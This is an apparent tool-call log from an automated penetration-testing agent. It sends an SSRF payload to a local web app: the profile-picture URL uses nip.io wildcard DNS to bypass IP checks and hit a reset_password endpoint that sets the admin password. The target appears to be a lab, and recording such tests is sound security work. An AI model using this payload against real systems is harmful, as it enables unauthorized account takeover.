# Action Call Record

## Action

- Name: directly_call_tool
- Human Readable Thought: 

## Params

```json
{"@action":"directly_call_tool","directly_call_reason":"用 nip.io 通配 DNS 测试应用是否解析后校验 IP（127.0.0.1.nip.io 解析到 127.0.0.1）","directly_call_tool_name":"do_http_request","directly_call_tool_params":{"form":{"email":"t1@example.com","first_name":"T","last_name":"U","profile_picture_url":"http://127.0.0.1.nip.io:32822/reset_password?username=admin\u0026newpassword=Pwned12345"},"headers":{"Cookie":"session=eyJ1c2VybmFtZSI6InRlc3RlcjEifQ.aw2OKg.-olm1gaqf3Dofu1kkIB9L79XQEQ"},"max-body-size":512,"method":"POST","url":"http://127.0.0.1:32822/profile"},"identifier":"ssrf_nipio"}
```

